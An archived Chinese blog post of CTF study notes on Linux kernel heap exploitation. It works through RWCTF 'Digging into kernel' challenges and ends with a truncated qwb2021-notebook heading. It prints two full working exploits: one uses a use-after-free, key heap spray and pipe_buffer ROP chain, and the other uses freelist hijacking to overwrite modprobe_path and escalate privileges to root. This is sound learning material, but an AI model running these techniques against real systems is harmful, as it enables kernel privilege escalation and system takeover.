---
title: kernel学习笔记2
author: ixout
blog_name: ixout's blog
blog_url: https://ixout.github.io/
source_url: https://ixout.github.io/posts/63384
published_at: '2024-01-08'
archived_at: '2027-01-02'
category: 03-binary-reverse
tags:
- kernel
- heap
summary: 几道内核堆例题用以巩固
license: 版权归原作者所有
content_hash: sha256:e152a19328a07c43771aaec66d709e9e7944ff95e113c43f43f586cbc53c7c92
---

> **原文标题**：kernel学习笔记2
> **作者 / 博客**：ixout（[ixout's blog](https://ixout.github.io/)）
> **原文链接**：<https://ixout.github.io/posts/63384>
> **发布日期**：2024-01-08 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# RWCTF2023 体验赛 - Digging into kernel 3

## 分析

首先看启动脚本

```sh
   1   │ #!/bin/sh
   2   │
   3   │ qemu-system-x86_64 \
   4   │     -m 128M \
   5   │     -nographic \
   6   │     -kernel ./bzImage \
   7   │     -initrd ./rootfs.img \
   8   │     -cpu kvm64,+smap,+smep \
   9   │     -monitor /dev/null \
  10   │     -append 'console=ttyS0 kaslr kpti=1 quiet oops=panic panic=1 init=/init' \
  11   │     -no-reboot \
  12   │     -snapshot \
  13   │     -s
  14   │
  15   │     #-enable-kvm \
───────┴────────────────────────────────────────
```

可以看到开启了smap,smep,kaslr,kpri等保护

再看init脚本

```sh
1   │ #!/bin/sh
   2   │
   3   │ mkdir /tmp
   4   │ mount -t proc none /proc
   5   │ mount -t sysfs none /sys
   6   │ mount -t devtmpfs none /dev
   7   │ mount -t tmpfs none /tmp
   8   │
   9   │ exec 0</dev/console
  10   │ exec 1>/dev/console
  11   │ exec 2>/dev/console
  12   │
  13   │ insmod /rwctf.ko
  14   │ chmod 666 /dev/rwctf
  15   │ chmod 700 /flag
  16   │ chmod 400 /proc/kallsyms
  17   │
  18   │ echo 1 > /proc/sys/kernel/kptr_restrict
  19   │ echo 1 > /proc/sys/kernel/dmesg_restrict
  20   │
  21   │ poweroff -d 120 -f &
  22   │
  23   │ echo -e "Boot took $(cut -d' ' -f1 /proc/uptime) seconds"
  24   │ setsid /bin/cttyhack setuidgid 1000 /bin/sh
  25   │
  26   │ umount /proc
  27   │ umount /sys
  28   │ umount /tmp
  29   │
  30   │ poweroff -d 0 -f
```

kptr_restrict参数控制是否对非特权用户隐藏内核符号地址的显示。

dmesg_restrict参数控制非特权用户对内核日志dmesg的访问权限。

为1就是非特权用户无权访问

那么主要就是利用rwctf.ko这个模块了

ida打开分析

```c
__int64 rwmod_init()
{
  unsigned int v0; // r12d

  v0 = -1;
  cdev = 255;
  qword_7A8 = (__int64)"rwctf";
  qword_7B0 = (__int64)&file_ops;
  if ( !(unsigned int)misc_register(&cdev) )
  {
    v0 = 0;
    printk(&unk_1B9);
  }
  return v0;
}
```

`misc_register()` 函数用于注册杂项字符设备

注册的函数真正有用的函数便只有ioctl

```c
__int64 __fastcall rwmod_ioctl(__int64 a1, int a2, __int64 a3)
{
  __int64 v3; // r12
  __int64 v5; // rbx
  __int64 v6; // rdi
  unsigned int v7; // [rsp+0h] [rbp-30h] BYREF
  unsigned int v8; // [rsp+4h] [rbp-2Ch]
  __int64 v9; // [rsp+8h] [rbp-28h]
  unsigned __int64 v10; // [rsp+18h] [rbp-18h]

  v10 = __readgsqword(0x28u);
  if ( !a3 )
    return -1LL;
  if ( a2 == 0xC0DECAFE )
  {
    if ( !copy_from_user(&v7, a3, 16LL) && v7 <= 1 )
      kfree(buf[v7]);
    return 0LL;
  }
  v3 = -1LL;
  if ( a2 == 0xDEADBEEF )
  {
    if ( copy_from_user(&v7, a3, 16LL) )
      return 0LL;
    v5 = v7;
    if ( v7 > 1 )
      return 0LL;
    buf[v5] = _kmalloc(v8, 3520LL);
    v6 = buf[v7];
    if ( !v6 )
      return 0LL;
    if ( v8 > 2147483647uLL )
      BUG();
    if ( copy_from_user(v6, v9, v8) )
      return 0LL;
  }
  return v3;
}
```

可以看到有明显的uaf漏洞,此外申请内存时最多只能同时控制两个obj

且必须申请后才能使用,这点倒是内核模块中似乎都如此

## 解法1

这个解法是ctf-wiki为了讲解heap-spray特意选用的一种方法,为了讲解这一技巧可能选用了不那么直接的方法

核心思路是通过uaf改大user_key_payload的datalen字段,以此做到溢出并泄露内核基址,并再次通过uaf写pipe管道的函数表字段从而完成最终利用

为了方便利用需要将decription长度和payload的长度区分开,以此简化利用模型,只需要考虑payload的两个obj

**add_key() 会先分配一个临时的 obj1 拷贝 payload 后再分配一个 obj2 作为 user_key_payload**，若我们先分配一个 obj 并释放后再调用 add_key() 则该 obj 不会直接成为 `user_key_payload` ，而是会在后续的数次分配中都作为拷贝 payload 的临时 obj 存在。

> 另一个显然的办法是程序提供了两个obj的管理,那就使用这两个指针来uaf,但这里wiki为了展示堆喷这一技巧选择就用一个指针来完成
>
> 此外个人的一个想法是能不能使得obj1与obj2位于两个kmem_cache分配器中,其中关键的user_key_payload位于192,临时obj1则位于128,有时间可以试试

**但我们可以通过堆喷将 UAF obj 分配到 user_key_payload**，考虑如下流程：

- 利用题目功能构建 UAF object。
- 堆喷射 `user_key_payload` ，UAF obj 作为拷贝 payload 的临时 obj 存在。
- `kmem_cache_cpu` 的 slub page 耗光，向 node 请求新的 slub page 分配 `user_key_payload` ，完成后 UAF obj 被释放并回到 `kmem_cache_node`。
- 继续堆喷 `user_key_payload` ，`kmem_cache_cpu` 的 slub page 耗光，向 node 请求新的 slub page 分配 `user_key_payload` 。
- UAF obj 所在页面被取回，UAF obj 被分配为 `user_key_payload` 。
- 利用题目功能再次释放 UAF obj，利用题目功能进行堆喷获取到该 obj，从而覆写 `user_key_payload` 。

可能有点难理解,简单来说就是每次add_key会使用两个obj,第一个是临时obj最终会释放,而我们的目标是uaf第二个user_key_payload,

每次add_key实际上slab减少一个obj,因此在耗尽第一个slab之前显然每次我们uaf控制的都是临时obj,但在第一个slab仅剩一个obj时,这个obj被用来做第一个临时obj,而去一个新的slab获取第二个obj用作user_key_payload,那么在这次add_key结束后,第一个obj又被释放,那么在第二个slab仅剩一个obj时,再来一次add_key就会使我们能够uaf的obj作为user_key_payload

接下来我们考虑越界读取什么数据，这里我们并不需要分配其他的结构体， `rcu_head->func` **函数指针在 rcu 对象被释放后才会被写入并调用，但调用完并不会将其置为 NULL**，因此我们可以通过释放密钥的方式在内核堆上留下内核函数指针，从而完成内核基址的泄露。即通过key_read泄露slab页中残余的函数指针

可以用来控制内核执行流的结构体有很多，但是我们需要考虑如何完整地执行 `commit_creds(prepare_kernel_cred(NULL))` 后再成功返回用户态，因此我们需要进行栈迁移以布置较为完整的 ROP gadget chain。

由于题目开启了 SMEP、SMAP 保护，因此我们只能在内核空间伪造函数表，同时内核中的大部分结构体的函数表为静态指定（例如 `tty->ops` 总是 `ptm（或pty）_unix98_ops`），因此我们还需要知道一个内容可控的内核对象的地址，从而在内核空间中伪造函数表。

wiki选择管道相关的结构体完成利用；在内核中，管道本质上是创建了一个**虚拟的 inode** 来表示的，对应的就是一个 `pipe_inode_info` 结构体：

```c
struct pipe_inode_info {
    struct mutex mutex;
    wait_queue_head_t rd_wait, wr_wait;
    unsigned int head;
    unsigned int tail;
    unsigned int max_usage;
    unsigned int ring_size;
#ifdef CONFIG_WATCH_QUEUE
    bool note_loss;
#endif
    unsigned int nr_accounted;
    unsigned int readers;
    unsigned int writers;
    unsigned int files;
    unsigned int r_counter;
    unsigned int w_counter;
    struct page *tmp_page;
    struct fasync_struct *fasync_readers;
    struct fasync_struct *fasync_writers;
    struct pipe_buffer *bufs;
    struct user_struct *user;
#ifdef CONFIG_WATCH_QUEUE
    struct watch_queue *watch_queue;
#endif
};//该结构体使用kmalloc-192分配
```

可以看到其中有一个bufs指针指向一个`struct pipe_buffer`，每个 `pipe_buffer` 结构体对应一张用以存储数据的内存页,虽然这个结构体不大,但是slab分配时会分配1024大小的obj

```c
struct pipe_buffer {
    struct page *page;
    unsigned int offset, len;
    const struct pipe_buf_operations *ops;
    unsigned int flags;
    unsigned long private;
};
```

`pipe_buf_operations` 为一张函数表，当我们对管道进行特定操作时内核便会调用该表上对应的函数，例如当我们关闭了管道的两端时，会触发 `pipe_buffer->pipe_buffer_operations->release` 这一指针，由此我们便能控制内核执行流，从而完成提权。

```c
struct pipe_buf_operations {
	/*
	 * ->confirm() verifies that the data in the pipe buffer is there
	 * and that the contents are good. If the pages in the pipe belong
	 * to a file system, we may need to wait for IO completion in this
	 * hook. Returns 0 for good, or a negative error value in case of
	 * error.
	 */
	int (*confirm)(struct pipe_inode_info *, struct pipe_buffer *);

	/*
	 * When the contents of this pipe buffer has been completely
	 * consumed by a reader, ->release() is called.
	 */
	void (*release)(struct pipe_inode_info *, struct pipe_buffer *);

	/*
	 * Attempt to take ownership of the pipe buffer and its contents.
	 * ->steal() returns 0 for success, in which case the contents
	 * of the pipe (the buf->page) is locked and now completely owned
	 * by the caller. The page may then be transferred to a different
	 * mapping, the most often used case is insertion into different
	 * file address space cache.
	 */
	int (*steal)(struct pipe_inode_info *, struct pipe_buffer *);

	/*
	 * Get a reference to the pipe buffer.
	 */
	bool (*get)(struct pipe_inode_info *, struct pipe_buffer *);
};
```

那么这里我们可以利用 UAF 使得 `user_key_payload` 与 `pipe_inode_info` 占据同一个 object， `pipe_inode_info` 刚好会将 `user_key_payload->datalen` 改为 `0xFFFF` (这个字段应该是一个指针,至于为什么会是ffff不太清除使得我们能够继续读取数据,为了能够泄露数据肯定是个先用其uaf `user_key_payload`再uaf`pipe_inode_info`，从而读取 `pipe_inode_info` 以泄露出 `pipe_buffer` 的地址。

而 `pipe_buffer` 是动态分配的，因此我们可以利用题目功能预先分配一个对象作为 `pipe_buffer` 并直接uaf在其上伪造函数表即可。

最终**exp**:

```c
#define _GNU_SOURCE
#include <sys/types.h>
#include <sys/ioctl.h>
#include <sys/prctl.h>
#include <sys/syscall.h>
#include <sys/mman.h>
#include <sys/wait.h>
#include <asm/ldt.h>
#include <stdio.h>
#include <signal.h>
#include <pthread.h>
#include <unistd.h>
#include <stdlib.h>
#include <string.h>
#include <fcntl.h>
#include <ctype.h>
#include <stdint.h>
#include "kernelpwn.h"

/* kmalloc-192 has only 21 objects on a slub, we don't need to spray to many */
#define KEY_SPRAY_NUM 40

#define PIPE_INODE_INFO_SZ 192
#define PIPE_BUFFER_SZ 1024

#define USER_FREE_PAYLOAD_RCU 0xffffffff813d8210
#define PREPARE_KERNEL_CRED 0xffffffff81096110
#define COMMIT_CREDS 0xffffffff81095c30
#define SWAPGS_RESTORE_REGS_AND_RETURN_TO_USERMODE 0xffffffff81e00ed0

#define PUSH_RSI_POP_RSP_POP_RBX_POP_RBP_POP_R12_RET 0xffffffff81250c9d
#define POP_RBX_POP_RBP_POP_R12_RET 0xffffffff81250ca4
#define POP_RDI_RET 0xffffffff8106ab4d
#define XCHG_RDI_RAX_DEC_STH_RET 0xffffffff81adfc70

int dev_fd;

struct node {
    uint32_t idx;
    uint32_t size;
    void *buf;
};

/**
 * @brief allocate an object bby kmalloc(size, __GFP_ZERO | GFP_KERNEL )
 * __GFP_RECLAIM = __GFP_KSWAPD_RECLAIM | __GFP_DIRECT_RECLAIM
 * GFP_KERNEL = __GFP_RECLAIM | __GFP_IO | __GFP_FS
 *
 * @param idx
 * @param size
 * @param buf
 */
void alloc(uint32_t idx, uint32_t size, void *buf)
{
    struct node n = {
        .idx = idx,
        .size = size,
        .buf = buf,
    };

    ioctl(dev_fd, 0xDEADBEEF, &n);
}

void del(uint32_t idx)
{
    struct node n = {
        .idx = idx,
    };

    ioctl(dev_fd, 0xC0DECAFE, &n);
}

int main(int argc, char **argv, char **envp)
{
    size_t *buf, pipe_buffer_addr;
    int key_id[KEY_SPRAY_NUM], victim_key_idx = -1, pipe_key_id;
    char desciption[0x100];
    int pipe_fd[2];
    int retval;

    /* fundamental works */
    bindCore(0);
    saveStatus();

    buf = malloc(sizeof(size_t) * 0x4000);

    dev_fd = open("/dev/rwctf", O_RDONLY);
    if (dev_fd < 0) {
        errExit("FAILED to open the /dev/rwctf file!");
    }

    /* construct UAF on user_key_payload */
    puts("[*] construct UAF obj and spray keys...");
    alloc(0, PIPE_INODE_INFO_SZ, buf);
    del(0);

    for (int i = 0; i < KEY_SPRAY_NUM; i++) {//KEY_SPRAY_NUM不一定非得是40,只要能使得耗尽两个slab即可
        snprintf(desciption, 0x100, "%s%d", "arttnba", i);
        key_id[i] = key_alloc(desciption, buf, PIPE_INODE_INFO_SZ - 0x18);
        if (key_id[i] < 0) {
            printf("[x] failed to alloc %d key!\n", i);
            errExit("FAILED to add_key()!");
        }
    }

    del(0);//uaf

    /* corrupt user_key_payload's header */
    puts("[*] corrupting user_key_payload...");

    buf[0] = 0;
    buf[1] = 0;
    buf[2] = 0x2000;

    for (int i = 0; i < (KEY_SPRAY_NUM * 2); i++) {
        alloc(0, PIPE_INODE_INFO_SZ, buf);//不太清楚为什么要循环这么多次,按照道理LIFO,第一个就应该是刚才del的0啊
    }

    /* check for oob-read and leak kernel base */
    puts("[*] try to make an OOB-read...");

    for (int i = 0; i < KEY_SPRAY_NUM; i++) {
        if (key_read(key_id[i], buf, 0x4000) > PIPE_INODE_INFO_SZ) {
            printf("[+] found victim key at idx: %d\n", i);
            victim_key_idx = i;
        } else {
            key_revoke(key_id[i]);
        }//如果读了超过192个字符,那么就说明其是victim,否则的话将其销毁置函数指针
    }

    if (victim_key_idx == -1) {
        errExit("FAILED at corrupt user_key_payload!");
    }

    kernel_offset = -1;
    for (int i = 0; i < 0x2000 / 8; i++) {
        if (buf[i] > kernel_base && (buf[i] & 0xfff) == 0x210) {
            kernel_offset = buf[i] - USER_FREE_PAYLOAD_RCU;
            kernel_base += kernel_offset;
            break;
        }//在读出来的内容中,挨个判断是否大于kernel_base并且以0x210结尾,是的话就基本确定其是所要的函数指针了,又一个疑问,这里其实有一定概率读出来的内容中并不存在函数指针的,例如目标obj位于slab的最后位置,而且就算确定有,那也是先读再销毁产生函数指针,靠Random freelist???
    }

    if (kernel_offset == -1) {
        errExit("FAILED to leak kernel addr!");
    }

    printf("\033[34m\033[1m[*] Kernel offset: \033[0m0x%lx\n", kernel_offset);
    printf("\033[32m\033[1m[+] Kernel base: \033[0m0x%lx\n", kernel_base);

    /* construct UAF on pipe_inode_buffer to leak pipe_buffer's addr */
    puts("[*] construct UAF on pipe_inode_info...");

    /* 0->1->..., the 1 will be the payload object */
    alloc(0, PIPE_INODE_INFO_SZ, buf);
    alloc(1, PIPE_INODE_INFO_SZ, buf);
    del(1);
    del(0);

    pipe_key_id = key_alloc("arttnba3pipe", buf, PIPE_INODE_INFO_SZ - 0x18);
    del(1);

    /* this object is for the pipe buffer */
    alloc(0, PIPE_BUFFER_SZ, buf);
    del(0);

    pipe(pipe_fd);//uaf PIPE_INODE_INFO and key_user_payload

    /* note that the user_key_payload->datalen is 0xFFFF now */
    retval = key_read(pipe_key_id, buf, 0xffff);
    pipe_buffer_addr = buf[16]; /* pipe_inode_info->bufs得到pipe_buffer的地址 *//
    printf("\033[32m\033[1m[+] Got pipe_buffer: \033[0m0x%lx\n",
            pipe_buffer_addr);

    /* construct fake pipe_buf_operations */
    memset(buf, 'A', sizeof(buf));

    buf[0] = *(size_t*) "arttnba3";
    buf[1] = *(size_t*) "arttnba3";
    buf[2] = pipe_buffer_addr + 0x18;  /* pipe_buffer->ops,是函数指针表指向buffer内部 */
    /* after release(), we got back here */
    buf[3] = kernel_offset + POP_RBX_POP_RBP_POP_R12_RET;
    /* pipe_buf_operations->release */
    buf[4] = kernel_offset + PUSH_RSI_POP_RSP_POP_RBX_POP_RBP_POP_R12_RET;//函数指针调用时第二个参数rsi就是buffer,所以之后才会又回到buf[3]
    buf[5] = *(size_t*) "arttnba3";
    buf[6] = *(size_t*) "arttnba3";
    buf[7] = kernel_offset + POP_RDI_RET;
    buf[8] = NULL;
    buf[9] = kernel_offset + PREPARE_KERNEL_CRED;
    buf[10] = kernel_offset + XCHG_RDI_RAX_DEC_STH_RET;
    buf[11] = kernel_offset + COMMIT_CREDS;
    buf[12] = kernel_offset + SWAPGS_RESTORE_REGS_AND_RETURN_TO_USERMODE + 0x31;
    buf[13] = *(size_t*) "arttnba3";
    buf[14] = *(size_t*) "arttnba3";
    buf[15] = getRootShell;
    buf[16] = user_cs;
    buf[17] = user_rflags;
    buf[18] = user_sp + 8; /* system() wants it : ( */
    buf[19] = user_ss;

    del(0);
    alloc(0, PIPE_BUFFER_SZ, buf);//uaf pipe_buffer

    /* trigger pipe_buf_operations->release */
    puts("[*] trigerring pipe_buf_operations->release()...");

    close(pipe_fd[1]);
    close(pipe_fd[0]);

    return 0;
}
```

### kernel密钥管理接口

在linux内核中有一套专门用于管理密钥的子系统,负责密钥的创建,读取,更新以及销毁等功能

内核提供了两个系统调用来负责这些操作

`add_key()`和`keyctl()`

```c
        #include <sys/types.h>
        #include <keyutils.h>

        key_serial_t add_key(const char *type, const char *description,
                                    const void *payload, size_t plen,
                                    key_serial_t keyring);
//...
       #include <asm/unistd.h>
       #include <linux/keyctl.h>
       #include <unistd.h>

       long syscall(__NR_keyctl, int operation, __kernel_ulong_t arg2,
                    __kernel_ulong_t arg3, __kernel_ulong_t arg4,
                    __kernel_ulong_t arg5);
```

当调用`add_key()`创建带有 `description` 字符串的、类型为 `"user"` 的、长度为 `plen` 的内容为 `payload` 的密钥时

- 首先会在内核空间中分配 obj 1 与 obj2，分配 flag 为 `GFP_KERNEL`，用以保存 `description` (字符串，最大大小为 4096)、`payload` (普通数据，大小无限制)
- 分配 obj3 保存 `description` ，分配 obj4 保存 `payload`，分配 flag 皆为 `GFP_KERNEL`
- 释放 obj1 与 obj2，返回密钥 id

其中 obj4 为一个 `user_key_payload` 结构体，定义如下：

```c
struct user_key_payload {
    struct rcu_head rcu;        /* RCU destructor */
    unsigned short  datalen;    /* length of this data */
    char        data[] __aligned(__alignof__(u64)); /* actual data */
};

//...

struct callback_head {
    struct callback_head *next;
    void (*func)(struct callback_head *head);
} __attribute__((aligned(sizeof(void *))));
#define rcu_head callback_head
```

由于decription和payload的长度都是可控的,那么`obj1-4`的大小其实也是可控的

类似于 `msg_msg`，`user_key_payload` 结构体有着一个固定大小的头部，其余空间用来存储来自用户空间的数据（密钥内容）。

`keyctl()` 系统调用为我们提供了读取、更新（分配新对象，释放旧对象）、销毁密钥（释放 payload）的功能，其中读取的最大长度由 `user_key_payload->datalen` 决定

读取 key 时的 len 应当**不小于 user_key_payload->datalen，否则会读取失败**,但是可以大于datalen。

当释放一个密钥时

内核中，对应的处理流程是`_x64_sys_keyctl() -> keyctl_revoke_key() -> key_revoke() -> user_revoke() -> call_rcu()`，在`call_rcu()`函数中将 `user_key_payload` 结构体的 `rcu.func` 设置成`user_free_payload_rcu()`函数的地址

## 解法2

## 解法3

# RWCTF2022 高校赛 - Digging into kernel 1 & 2

## 分析

启动脚本

```sh
qemu-system-x86_64 \
    -kernel bzImage \
    -initrd rootfs.cpio \
    -append "console=ttyS0 root=/dev/ram rdinit=/sbin/init quiet kalsr" \
    -cpu kvm64,+smep,+smap \
    -monitor null \
    --nographic
```

开启了smap,smep

又可以发现开启了kpti

```sh
cat /sys/devices/system/cpu/vulnerabilities/*
Processor vulnerable
Mitigation: PTE Inversion
Vulnerable: Clear CPU buffers attempted, no microcode; SMT Host state unknown
Mitigation: PTI
Vulnerable
Mitigation: usercopy/swapgs barriers and __user pointer sanitization
Mitigation: Full generic retpoline, STIBP: disabled, RSB filling
Not affected
```

这个题目给的cpio中并没有init脚本

不过可以发现 `xkmod.ko` ，按照惯例这应当就是有漏洞的 LKM，拖入 IDA 进行分析。

在模块载入时会新建一个 kmem_cache 叫 `"lalala"`，对应 object 大小是 192，这里我们注意到后面三个参数都是 0 ，对应的是 align(对齐),flags(标志位),ctor(构造函数)，由于没有设置 `SLAB_ACCOUNT` 标志位故该 `kmem_cache` **会默认与 kmalloc-192 合并**。

```c
int __cdecl xkmod_init()
{
  kmem_cache *v0; // rax

  printk(&unk_1E4);
  misc_register(&xkmod_device);
  v0 = (kmem_cache *)kmem_cache_create("lalala", 192LL, 0LL, 0LL, 0LL);
  buf = 0LL;
  s = v0;
  return 0;
}
```

其他的主要就是实现了ioctl,以及在关闭文件时会释放object

```c
void __fastcall xkmod_ioctl(__int64 a1, int a2, __int64 a3)
{
  __int64 v3; // [rsp+0h] [rbp-20h] BYREF
  unsigned int v4; // [rsp+8h] [rbp-18h]
  unsigned int v5; // [rsp+Ch] [rbp-14h]
  unsigned __int64 v6; // [rsp+10h] [rbp-10h]

  v6 = __readgsqword(0x28u);
  if ( a3 )
  {
    copy_from_user(&v3, a3, 16LL);
    if ( a2 == 107374182 )
    {
      if ( buf && v5 <= 0x50 && v4 <= 0x70 )
      {
        copy_from_user((char *)buf + (int)v4, v3, (int)v5);
        return;
      }
    }
    else
    {
      if ( a2 != 125269879 )
      {
        if ( a2 == 17895697 )
          buf = (void *)kmem_cache_alloc(s, 3264LL);
        return;
      }
      if ( buf && v5 <= 0x50 && v4 <= 0x70 )
      {
        copy_to_user(v3, (char *)buf + (int)v4);
        return;
      }
    }
    xkmod_ioctl_cold();
  }
}
```

这里的 buf 是一个全局指针，我们可以注意到 ioctl 中所有的操作**都没有上锁**。

漏洞点主要在关闭设备文件时会释放掉 buf，但是没有将 buf 指针置 NULL，**只要我们同时打开多个设备文件便能完成 UAF**。

需要的结构体如下

```c
struct Data
{
    size_t *ptr;
    unsigned int offset;
    unsigned int length;
}data;
```

## 漏洞利用

### 任意地址读写

首先因为uaf的存在,我们能够泄露一个object释放之后的内容

而kmem_cache的offset成员,决定了一个obj释放后的next指针位置

这里经过测试可以前八个字节就是一个内核地址,但是每次的页内偏移不同

由此可以知道

1. `offset==0`
2. 开启了RANDOM_FREELIST 保护
3. 没有开启HARDENED_FREELIST保护

freelist 随机化保护并非是一个运行时保护，而是在为 slub 分配页面时会将页面内的 object 指针随机打乱，**但是在后面的分配释放中依然遵循着后进先出的原则**，因此我们可以先获得一个 object 的 UAF，修改其 next 为我们想要分配的地址，之后我们连续进行两次分配**便能够成功获得目标地址上的 object ，实现任意地址读写**。

但这么做有着一个小问题，当我们分配到目标地址时**目标地址前 8 字节的数据会被写入 freelist，而这通常并非一个有效的地址**，从而导致 kernel panic，因此我们应当尽量选取目标地址往前的一个有着 8 字节 0 的区域，从而使得 freelist 获得一个 **NULL 指针**，促使 kmem_cache 向 buddy system 请求一个新的 slub，这样就不会发生 crash。

### 泄露基址

接下来我们考虑如何泄露内核基址，虽然题目新建的 `kmem_cache` 会默认与 `kmalloc-192` 合并，但为了还原出题人原始意图，我们还是将其当作一个独立的 `kmem_cache` 来完成利用。

在内核 “堆基址”（`page_offset_base`） + `0x9d000` 处存放着 `secondary_startup_64(0xffffffff81000030)` 函数的地址，而我们可以从 free object 的 next 指针获得一个堆上地址，从而去猜测堆的基址，之后分配到一个 `堆基址 + 0x9d000` 处的 object 以泄露内核基址，这个地址前面刚好有一片为 NULL 的区域方便我们分配。

若是没有猜中，笔者认为直接重试即可，但这里需要注意的是我们不能够直接退出，而应当保留原进程的文件描述符打开，否则会在退出进程时触发 slub 的 double free 检测，不过经笔者测验大部分情况下都能够猜中堆基址。

### 修改modprobe_path以root执行程序

接下来我们考虑如何通过任意地址写完成利用，比较常规的做法是覆写内核中的一些全局的可写的函数表（例如 `n_tty_ops`）来劫持内核执行流，这里选择覆写 `modprobe_path` 从而以 root 执行程序。

当我们尝试去执行(execve)一个非法的文件(file magic not found,即文件格式头错误)，内核会经历如下调用链：

```
entry_SYSCALL_64()
    sys_execve()
        do_execve()
            do_execveat_common()
                bprm_execve()
                    exec_binprm()
                        search_binary_handler()
                            __request_module() // wrapped as request_module
                                call_modprobe()
```

其中 `call_modprobe()` 定义于 `kernel/kmod.c`，我们主要关注这部分代码（以下来着内核源码 5.14）：

```c
static int call_modprobe(char *module_name, int wait)
{
    //...
    argv[0] = modprobe_path;//argv[0]即运行程序名
    argv[1] = "-q";
    argv[2] = "--";
    argv[3] = module_name;  /* check free_modprobe_argv() */
    argv[4] = NULL;

    info = call_usermodehelper_setup(modprobe_path, argv, envp, GFP_KERNEL,
                     NULL, free_modprobe_argv, NULL);
    if (!info)
        goto free_module_name;

    return call_usermodehelper_exec(info, wait | UMH_KILLABLE);
    //...
```

在这里调用了函数 `call_usermodehelper_exec()` 将 `modprobe_path` 作为可执行文件路径以 root 权限将其执行，这个地址上默认存储的值为`/sbin/modprobe`。

我们不难想到的是：若是我们能够劫持 modprobe_path，将其改写为我们指定的恶意脚本的路径，随后我们再执行一个非法文件，**内核将会以 root 权限执行我们的恶意脚本**。

modprobe_path的地址可以由符号名直接搜索到

但是有些vmlinux似乎去除了这个符号

这个时候就可以通过搜索modprobe_path的初始符号值`/sbin/modprobe`寻找

![](./images/01.webp)

例如本题最终底下那个就是modprobe的地址,最顶上那个对应直接映射区

又或者在`/proc/kallsyms`文件夹下找

`grep modprobe_path /proc/kallsyms`

## exp

流程就是利用uaf写一个obj的next指针

首先泄露page_offset_base进而再次泄露page_offset_base+0x9d000处的内核函数指针

从而得到内核映射基址

然后uaf写modprobe_path为创建的利用程序路径

最后打开一个非法文件触发利用

```c
#define _GNU_SOURCE
#include <fcntl.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <unistd.h>
#include <sched.h>

#define MODPROBE_PATH 0xffffffff82444700

struct Data
{
    size_t *ptr;
    unsigned int offset;
    unsigned int length;
};

#define ROOT_SCRIPT_PATH  "/home/getshell"
char root_cmd[] = "#!/bin/sh\nchmod 777 /flag";

/* bind the process to specific core */
void bindCore(int core)
{
    cpu_set_t cpu_set;

    CPU_ZERO(&cpu_set);
    CPU_SET(core, &cpu_set);
    sched_setaffinity(getpid(), sizeof(cpu_set), &cpu_set);

    printf("\033[34m\033[1m[*] Process binded to core \033[0m%d\n", core);
}

void errExit(char *msg)
{
    printf("\033[31m\033[1m[x] Error at: \033[0m%s\n", msg);
    exit(EXIT_FAILURE);
}

void allocBuf(int dev_fd, struct Data *data)
{
    ioctl(dev_fd, 0x1111111, data);
}

void editBuf(int dev_fd, struct Data *data)
{
    ioctl(dev_fd, 0x6666666, data);
}

void readBuf(int dev_fd, struct Data *data)
{
    ioctl(dev_fd, 0x7777777, data);
}

int main(int argc, char **argv, char **envp)
{
    int dev_fd[5], root_script_fd, flag_fd;
    size_t kernel_heap_leak, kernel_text_leak;
    size_t kernel_base, kernel_offset, page_offset_base;
    char flag[0x100];
    struct Data data;

    /* fundamental works */
    bindCore(0);

    for (int i = 0; i < 5; i++) {
        dev_fd[i] = open("/dev/xkmod", O_RDONLY);
    }

    /* create fake modprobe_path file */
    root_script_fd = open(ROOT_SCRIPT_PATH, O_RDWR | O_CREAT);
    write(root_script_fd, root_cmd, sizeof(root_cmd));
    close(root_script_fd);
    system("chmod +x " ROOT_SCRIPT_PATH);

    /* construct UAF */
    data.ptr = malloc(0x1000);
    data.offset = 0;
    data.length = 0x50;
    memset(data.ptr, 0, 0x1000);

    allocBuf(dev_fd[0], &data);
    editBuf(dev_fd[0], &data);
    close(dev_fd[0]);

    /* leak kernel heap addr and guess the page_offset_base */
    readBuf(dev_fd[1], &data);
    kernel_heap_leak = data.ptr[0];
    page_offset_base = kernel_heap_leak & 0xfffffffff0000000;//直接映射区的后28位一般是0

    printf("[+] kernel heap leak: 0x%lx\n", kernel_heap_leak);
    printf("[!] GUESSING page_offset_base: 0x%lx\n", page_offset_base);

    /* try to alloc fake chunk at (page_offset_base + 0x9d000 - 0x10) */
    puts("[*] leaking kernel base...");

    data.ptr[0] = page_offset_base + 0x9d000 - 0x10;
    data.offset = 0;
    data.length = 8;

    editBuf(dev_fd[1], &data);
    allocBuf(dev_fd[1], &data);
    allocBuf(dev_fd[1], &data);

    data.length = 0x40;
    readBuf(dev_fd[1], &data);
    if ((data.ptr[2] & 0xfff) != 0x30) {
        printf("[!] invalid data leak: 0x%lx\n", data.ptr[2]);
        errExit("\033[31m\033[1m[x] FAILED TO HIT page_offset_base! TRY AGAIN!");
    }

    kernel_base = data.ptr[2] - 0x30;
    kernel_offset = kernel_base - 0xffffffff81000000;
    printf("\033[32m\033[1m[+] kernel base:\033[0m 0x%lx\n", kernel_base);
    printf("\033[32m\033[1m[+] kernel offset:\033[0m 0x%lx\n", kernel_offset);

    /* hijack the modprobe_path, we'll let it requesting new slub page for it */
    puts("[*] hijacking modprobe_path...");

    allocBuf(dev_fd[1], &data);
    close(dev_fd[1]);

    data.ptr[0] = kernel_offset + MODPROBE_PATH - 0x10;
    data.offset = 0;
    data.length = 0x8;

    editBuf(dev_fd[2], &data);
    allocBuf(dev_fd[2], &data);
    allocBuf(dev_fd[2], &data);

    strcpy((char *) &data.ptr[2], ROOT_SCRIPT_PATH);
    data.length = 0x30;
    editBuf(dev_fd[2], &data);

    /* trigger the fake modprobe_path */
    puts("[*] trigerring fake modprobe_path...");

    system("echo -e '\\xff\\xff\\xff\\xff' > /home/fake");
    system("chmod +x /home/fake");
    system("/home/fake");

    /* read flag */
    memset(flag, 0, sizeof(flag));

    flag_fd = open("/flag", O_RDWR);
    if (flag_fd < 0) {
        errExit("failed to chmod flag!");
    }

    read(flag_fd, flag, sizeof(flag));
    printf("\033[32m\033[1m[+] Got flag: \033[0m%s\n", flag);

    return 0;
}
```

# qwb2021-notebook

启动脚本

```sh
#!/bin/sh
stty intr ^]
